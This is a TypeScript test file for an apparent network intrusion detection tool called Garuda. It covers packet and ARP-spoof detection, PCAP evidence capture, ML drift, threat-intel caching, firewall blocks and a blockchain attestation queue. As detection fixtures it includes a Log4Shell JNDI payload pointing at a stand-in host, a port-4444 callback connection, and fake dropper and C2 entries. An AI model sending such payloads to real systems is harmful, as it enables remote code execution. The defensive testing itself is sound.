import test from 'node:test';
import assert from 'node:assert/strict';
import crypto from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { LivePacketIDS, RollingPcapRingBuffer } from './packetIds';
import { buildSyntheticEthernetFrame, parsePcapBuffer } from './pcapParser';
import { BehavioralMLEngine, ConceptDriftDetector } from './mlEngine';
import {
  hashBinaryFileSha256,
  inspectRunningProcesses,
  syncThreatIntelFeeds,
} from './osProbes';
import {
  CURRENT_SCHEMA_VERSION,
  GarudaSqlDatabase,
  parsePostgresDatabaseUrl,
} from './sqlDatabase';
import {
  QUARANTINE_TTL_PRESETS,
  reapExpiredQuarantines,
  resolveTtlMinutes,
  scheduleAutoUnblock,
} from './firewallManager';
import { GarudaStore } from './store';

function makeTempDir(prefix: string): string {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix));
}

test('Packet IDS zero-dep fallback inspects OS socket tables and DNS cache when tshark is unavailable', () => {
  const tmpDir = makeTempDir('garuda-ids-fallback-');
  const ids = new LivePacketIDS({ evidenceDir: tmpDir });

  // Seed gateway baseline ARP first, then trigger spoof + socket + DNS cache fallback poll
  ids.ingestPacket(
    { timestamp_ms: Date.now(), protocol: 'ARP', src_ip: '192.168.1.1', src_mac: '70:85:C2:44:10:01' },
    '192.168.1.1',
    '70:85:C2:44:10:01',
  );

  const result = ids.runZeroDepFallbackPoll('192.168.1.1', '70:85:C2:44:10:01', {
    arp: () => [{ ip: '192.168.1.1', mac: 'DE:AD:BE:EF:13:37' }],
    sockets: () => [
      {
        timestamp_ms: Date.now(),
        protocol: 'TCP',
        src_ip: '192.168.1.14',
        dst_ip: '185.220.101.45',
        dst_port: 4444,
        tcp_flags: 'PA',
        payload_snippet: 'os_socket_table TCP 192.168.1.14:51234 -> 185.220.101.45:4444',
      },
      {
        timestamp_ms: Date.now(),
        protocol: 'TCP',
        src_ip: '192.168.1.14',
        dst_ip: '192.168.1.99',
        dst_port: 5555,
        tcp_flags: 'S',
        payload_snippet: 'os_socket_table TCP 192.168.1.14:51235 -> 192.168.1.99:5555',
      },
    ],
    dnsCache: () => [
      {
        timestamp_ms: Date.now(),
        protocol: 'DNS',
        src_ip: '127.0.0.1',
        dst_ip: '1.1.1.1',
        dst_port: 53,
        domain: 'xk9q2z7m4p1w8v3b6n5c.top',
      },
    ],
  });

  assert.equal(result.arp_polled, 1);
  assert.equal(result.sockets_polled, 2);
  assert.equal(result.dns_cache_polled, 1);
  assert.ok(result.detections.some((d) => d.vector_id === 'arp_spoofing'));

  const status = ids.getStatus();
  assert.equal(status.available_backends.os_socket_dns_fallback, true);
  assert.ok(status.socket_connections_observed >= 2);
  assert.ok(status.dns_cache_entries_observed >= 1);
  // CRITICAL ARP spoof should have automatically flushed a real .pcap file into evidenceDir
  assert.ok(status.evidence_pcaps_written >= 1);
  assert.ok(status.last_evidence_file && status.last_evidence_file.endsWith('.pcap'));

  const writtenPath = path.join(tmpDir, status.last_evidence_file!);
  assert.equal(fs.existsSync(writtenPath), true);
  const decoded = parsePcapBuffer(fs.readFileSync(writtenPath));
  assert.ok(decoded.length >= 1);

  fs.rmSync(tmpDir, { recursive: true, force: true });
});

test('60-second rolling PCAP ring buffer evicts stale frames and flushes Wireshark-valid PCAP on CRITICAL alert', () => {
  const tmpDir = makeTempDir('garuda-pcap-ring-');
  const ring = new RollingPcapRingBuffer(60_000, 100);
  const baseMs = 1_750_000_000_000;

  // Frame older than 60s should be pruned when a newer frame arrives
  ring.push(
    buildSyntheticEthernetFrame({
      timestamp_ms: baseMs - 65_000,
      protocol: 'TCP',
      src_ip: '10.0.0.5',
      dst_ip: '10.0.0.10',
      dst_port: 80,
      tcp_flags: 'SYN',
    }),
    baseMs - 65_000,
  );
  ring.push(
    buildSyntheticEthernetFrame({
      timestamp_ms: baseMs - 10_000,
      protocol: 'DNS',
      src_ip: '10.0.0.5',
      dst_ip: '1.1.1.1',
      dst_port: 53,
      domain: 'api.example.com',
    }),
    baseMs - 10_000,
  );
  ring.push(
    buildSyntheticEthernetFrame({
      timestamp_ms: baseMs,
      protocol: 'HTTP',
      src_ip: '10.0.0.99',
      dst_ip: '10.0.0.10',
      dst_port: 8080,
      payload_snippet: 'GET /login?q=${jndi:ldap://evil.test/a} HTTP/1.1\r\nHost: victim\r\n\r\n',
    }),
    baseMs,
  );

  assert.equal(ring.size(baseMs), 2);
  const flushed = ring.flushToPcapFile(tmpDir, 'critical_log4shell', baseMs);
  assert.ok(flushed);
  assert.equal(flushed!.frames_written, 2);
  assert.ok(flushed!.bytes > 40);

  const parsed = parsePcapBuffer(fs.readFileSync(flushed!.path));
  assert.equal(parsed.length, 2);
  assert.ok(parsed.some((p) => p.protocol === 'DNS'));
  assert.ok(parsed.some((p) => p.protocol === 'HTTP' || p.protocol === 'TCP'));

  fs.rmSync(tmpDir, { recursive: true, force: true });
});

test('ML Isolation Forest trees and Welford baselines persist to SQLite and concept drift triggers auto-recalibration', () => {
  const tmpDir = makeTempDir('garuda-ml-persist-');
  const statePath = path.join(tmpDir, 'state.json');

  const store1 = new GarudaStore(statePath);
  const serializedDevs = store1.devices.map((d) => store1.serializeDevice(d));
  for (let i = 0; i < 6; i++) {
    store1.ml.evaluateSnapshot(serializedDevs, []);
  }
  const metricsBefore = store1.ml.evaluateModelQuality();
  assert.ok(metricsBefore.persisted_tree_count > 0);
  assert.ok(metricsBefore.welford_devices_tracked >= 1);

  const mlExport1 = store1.ml.exportState();
  assert.ok(mlExport1.isolationForest && mlExport1.isolationForest.trees.length > 0);
  store1.shutdown();

  // Reopen fresh GarudaStore from the same SQLite database and verify trees & Welford stats survived
  const store2 = new GarudaStore(statePath);
  const mlExport2 = store2.ml.exportState();
  assert.ok(mlExport2.isolationForest);
  assert.equal(mlExport2.isolationForest!.trees.length, mlExport1.isolationForest!.trees.length);
  assert.deepEqual(
    Object.keys(mlExport2.welfordStats).sort(),
    Object.keys(mlExport1.welfordStats).sort(),
  );
  store2.shutdown();

  // Verify ADWIN / Page-Hinkley concept-drift detector fires on sharp network topology shift
  const drift = new ConceptDriftDetector();
  let detected = false;
  for (let i = 0; i < 20; i++) {
    drift.observe(5.0 + (i % 2) * 0.4);
  }
  for (let i = 0; i < 15; i++) {
    const res = drift.observe(85.0 + (i % 3));
    if (res.driftDetected) {
      detected = true;
      assert.ok(res.detector === 'adwin' || res.detector === 'page_hinkley');
      break;
    }
  }
  assert.equal(detected, true);

  // Also verify BehavioralMLEngine.observeTopologyMetric triggers automatic recalibration
  const ml = new BehavioralMLEngine();
  for (let i = 0; i < 20; i++) ml.observeTopologyMetric(4.5);
  let recalibrated = false;
  for (let i = 0; i < 15; i++) {
    const obs = ml.observeTopologyMetric(110.0);
    if (obs.recalibrated) {
      recalibrated = true;
      break;
    }
  }
  assert.equal(recalibrated, true);
  assert.ok(ml.evaluateModelQuality().drift_events_detected >= 1);

  fs.rmSync(tmpDir, { recursive: true, force: true });
});

test('Threat-intel syncer caches feeds with TTL & ETag 304 and process HIDS verifies binary SHA-256 reputation', async () => {
  const tmpDir = makeTempDir('garuda-ti-hids-');
  const cachePath = path.join(tmpDir, 'threat_intel_cache.json');
  let fetchCalls = 0;
  const observedIfNoneMatch: string[] = [];

  const mockFetch = (async (input: string | URL | Request, init?: RequestInit) => {
    fetchCalls += 1;
    const url = String(input);
    const hdrs = (init?.headers || {}) as Record<string, string>;
    if (hdrs['If-None-Match']) observedIfNoneMatch.push(hdrs['If-None-Match']);

    if (hdrs['If-None-Match'] === '"etag-v1"') {
      return new Response(null, { status: 304, headers: { ETag: '"etag-v1"' } });
    }
    if (url.includes('feodotracker')) {
      return new Response('# Feodo\n203.0.113.55\n198.51.100.44\n', {
        status: 200,
        headers: { ETag: '"etag-v1"' },
      });
    }
    if (url.includes('urlhaus')) {
      return new Response('# URLhaus\nhttps://dropper.malicious.test/payload.bin\n', {
        status: 200,
        headers: { ETag: '"etag-v1"' },
      });
    }
    const sampleHash = crypto.createHash('sha256').update('GARUDA_MALICIOUS_BINARY_SAMPLE').digest('hex');
    return new Response(`127.0.0.1 c2.threatfox.test\n${sampleHash},ThreatFox-Sliver-C2\n`, {
      status: 200,
      headers: { ETag: '"etag-v1"' },
    });
  }) as typeof fetch;

  const t0 = 1_750_000_000_000;
  const first = await syncThreatIntelFeeds({ cachePath, ttlSec: 600, nowMs: t0, fetchFn: mockFetch });
  assert.equal(first.live_synced, true);
  assert.equal(first.from_cache, false);
  assert.equal(fetchCalls, 3);
  assert.ok(first.feodo_ips.includes('203.0.113.55'));
  assert.ok(first.urlhaus_hosts.includes('dropper.malicious.test'));
  assert.ok(first.threatfox_hosts.includes('c2.threatfox.test'));

  const cached = await syncThreatIntelFeeds({ cachePath, ttlSec: 600, nowMs: t0 + 120_000, fetchFn: mockFetch });
  assert.equal(cached.from_cache, true);
  assert.equal(fetchCalls, 3);

  const revalidated = await syncThreatIntelFeeds({
    cachePath,
    ttlSec: 600,
    nowMs: t0 + 700_000,
    fetchFn: mockFetch,
  });
  assert.equal(revalidated.from_cache, false);
  assert.equal(revalidated.http_304_hits, 3);
  assert.equal(observedIfNoneMatch.length, 3);
  assert.ok(revalidated.feodo_ips.includes('203.0.113.55'));

  const fakeMalwareBin = path.join(tmpDir, 'evil_implant.elf');
  fs.writeFileSync(fakeMalwareBin, 'GARUDA_MALICIOUS_BINARY_SAMPLE');
  const expectedSha = hashBinaryFileSha256(fakeMalwareBin).sha256;
  assert.ok(expectedSha);

  const procReport = inspectRunningProcesses({
    maliciousSha256Map: revalidated.malicious_sha256_hashes,
    customEntries: [
      { pid: '4242', cmd: fakeMalwareBin, exePath: fakeMalwareBin },
      { pid: '4243', cmd: '/usr/bin/ghost (deleted)', exePath: '/usr/bin/ghost (deleted)' },
    ],
  });
  assert.equal(procReport.binaries_hashed, 1);
  assert.ok(procReport.findings.some((f) => f.engine === 'sha256_binary_reputation' && f.sha256 === expectedSha));
  assert.ok(procReport.findings.some((f) => f.name.includes('Fileless In-Memory Process')));

  fs.rmSync(tmpDir, { recursive: true, force: true });
});

test('SQL database applies versioned migrations, prunes >30-day resolved telemetry, and parses PostgreSQL DATABASE_URL', async () => {
  const tmpDir = makeTempDir('garuda-sql-');
  const dbPath = path.join(tmpDir, 'test.sqlite');
  const db = new GarudaSqlDatabase(dbPath, {
    databaseUrl: 'postgresql://garuda_user:superSecretPass@db.example.internal:5433/garuda_prod?sslmode=require',
    retentionDays: 30,
  });

  const status = db.getStatus();
  assert.equal(status.schema_version, CURRENT_SCHEMA_VERSION);
  assert.equal(status.applied_migrations.length, 4);
  assert.equal(status.postgres_url_configured, true);
  assert.equal(status.postgres.host, 'db.example.internal');
  assert.equal(status.postgres.port, 5433);
  assert.equal(status.postgres.database, 'garuda_prod');
  assert.ok(!status.postgres.masked_url?.includes('superSecretPass'));

  const parsedEmpty = parsePostgresDatabaseUrl('');
  assert.equal(parsedEmpty.configured, false);

  const nowMs = Date.now();
  const oldIso = new Date(nowMs - 45 * 86_400_000).toISOString();
  const freshIso = new Date(nowMs - 2 * 86_400_000).toISOString();

  db.syncState({
    schema_version: 11,
    saved_at: freshIso,
    ledger_blocks: [
      {
        block_index: 0,
        event_type: 'genesis_boot',
        payload_sha256: 'a'.repeat(64),
        block_hash: 'b'.repeat(64),
        merkle_root: 'c'.repeat(64),
        anchor_status: 'local_signed',
        timestamp_utc: oldIso,
      },
    ],
    devices: [],
    alerts: [
      { id: 1, severity: 'warning', category: 'active_attack', attack_type: 'scan', title: 'Old Resolved', resolved: true, created_at: oldIso },
      { id: 2, severity: 'critical', category: 'active_attack', attack_type: 'arp_spoof', title: 'Old Unresolved Critical', resolved: false, created_at: oldIso },
      { id: 3, severity: 'warning', category: 'active_attack', attack_type: 'scan', title: 'Recent Resolved', resolved: true, created_at: freshIso },
    ],
    firewall_logs: [
      { id: 1, target_ip: '203.0.113.10', rule_name: 'R1', action: 'block', enforced: true, command_used: 'iptables', created_at: oldIso },
      { id: 2, target_ip: '203.0.113.11', rule_name: 'R2', action: 'block', enforced: true, command_used: 'iptables', created_at: freshIso },
    ],
    users: [],
    audit_logs: [
      { id: 1, actor: 'admin', action: 'OLD_EVENT', target: 'x', detail: 'old', created_at: oldIso },
      { id: 2, actor: 'admin', action: 'NEW_EVENT', target: 'y', detail: 'new', created_at: freshIso },
    ],
    doctor_history: [],
    fleet_reports: [],
    settings: {},
    malware_summary: {},
    lockdown_active: false,
    arp_pinned_ssids: [],
    ml_baseline_samples: [],
    welford_stats: {},
    admin_claimed: false,
    counters: { device: 1, alert: 4, fw: 3, user: 1, audit: 3, doctor: 1, fleet: 1 },
  });

  const prune = db.pruneExpiredTelemetry(30, nowMs);
  assert.equal(prune.deleted.alerts, 1);
  assert.equal(prune.deleted.audit_logs, 1);
  assert.equal(prune.deleted.firewall_logs, 1);
  assert.equal(db.getStatus().tables.alerts, 2);
  assert.equal(db.getStatus().tables.ledger_blocks, 1);

  db.close();
  fs.rmSync(tmpDir, { recursive: true, force: true });
});

test('Firewall TTL presets + background reaper auto-expire temporary blocks and pre-lockdown snapshot safely rolls back', () => {
  assert.equal(resolveTtlMinutes('15m'), QUARANTINE_TTL_PRESETS['15m']);
  assert.equal(resolveTtlMinutes('1h'), 60);
  assert.equal(resolveTtlMinutes('24h'), 1440);

  const expiredList: string[] = [];
  const startMs = 1_750_000_000_000;
  scheduleAutoUnblock('198.51.100.77', '15m', 'Temporary scan block', (ip) => expiredList.push(ip), startMs);

  assert.deepEqual(reapExpiredQuarantines(startMs + 5 * 60_000), []);
  assert.deepEqual(reapExpiredQuarantines(startMs + 16 * 60_000), ['198.51.100.77']);
  assert.deepEqual(expiredList, ['198.51.100.77']);

  const tmpDir = makeTempDir('garuda-fw-rollback-');
  const store = new GarudaStore(path.join(tmpDir, 'state.json'));
  store.addFirewallLog('203.0.113.88', 'block', 'C2 server', '1h');
  assert.ok(store.getBlockedIps().includes('203.0.113.88'));

  const lockRes = store.addFirewallLog('0.0.0.0/0', 'lockdown_on', 'Emergency Lockdown');
  assert.equal(store.lockdownActive, true);
  assert.ok(lockRes.pre_lockdown_snapshot_id && lockRes.pre_lockdown_snapshot_id > 0);

  const rollback = store.rollbackFirewallLockdown('admin');
  assert.equal(rollback.rolled_back, true);
  assert.equal(store.lockdownActive, false);
  assert.ok(rollback.preserved_blocked_ips.includes('203.0.113.88'));
  assert.ok(store.getBlockedIps().includes('203.0.113.88'));

  store.shutdown();
  fs.rmSync(tmpDir, { recursive: true, force: true });
});

test('Web3 EVM attestation retry queue persists in SQLite across restarts with exponential backoff and recovers on RPC online', async () => {
  const tmpDir = makeTempDir('garuda-web3-retry-');
  const statePath = path.join(tmpDir, 'state.json');

  const store1 = new GarudaStore(statePath);
  const prepared = store1.ledger.anchorMerkleRootEvm('GARUDA-PROD-LAN');
  assert.ok(prepared.queue_item.abi_calldata?.startsWith('0x'));

  const offlineFetch = (async () => {
    throw new Error('ECONNREFUSED: RPC node offline');
  }) as typeof fetch;

  const t0 = 1_750_000_000_000;
  const fail1 = await store1.ledger.anchorQueue.processPending('https://rpc.offline.test', {
    force: true,
    nowMs: t0,
    fetchFn: offlineFetch,
  });
  assert.equal(fail1.retrying, 1);
  assert.equal(fail1.queue[0].status, 'retry_backoff');
  assert.equal(fail1.queue[0].attempts, 1);
  assert.equal(fail1.queue[0].backoff_sec, 10);

  const fail2 = await store1.ledger.anchorQueue.processPending('https://rpc.offline.test', {
    force: true,
    nowMs: t0 + 15_000,
    fetchFn: offlineFetch,
  });
  assert.equal(fail2.queue[0].attempts, 2);
  assert.equal(fail2.queue[0].backoff_sec, 30);
  store1.shutdown();

  const store2 = new GarudaStore(statePath);
  const restoredQueue = store2.ledger.anchorQueue.getAll();
  assert.equal(restoredQueue.length, 1);
  assert.equal(restoredQueue[0].merkle_root, prepared.merkle_root);
  assert.equal(restoredQueue[0].attempts, 2);
  assert.equal(restoredQueue[0].status, 'retry_backoff');

  const recoveredFetch = (async () =>
    new Response(
      JSON.stringify([
        { jsonrpc: '2.0', id: 1, result: '0x13882' },
        { jsonrpc: '2.0', id: 2, result: '0x104a9f' },
      ]),
      { status: 200, headers: { 'Content-Type': 'application/json' } },
    )) as typeof fetch;

  const recovered = await store2.ledger.anchorQueue.processPending('https://rpc.amoy.recovered.test', {
    force: true,
    nowMs: t0 + 60_000,
    fetchFn: recoveredFetch,
  });
  assert.equal(recovered.anchored, 1);
  assert.equal(recovered.queue[0].status, 'anchored_evm');
  assert.equal(recovered.queue[0].chain_id, '0x13882');
  assert.equal(recovered.queue[0].block_number, '0x104a9f');

  store2.shutdown();
  fs.rmSync(tmpDir, { recursive: true, force: true });
});
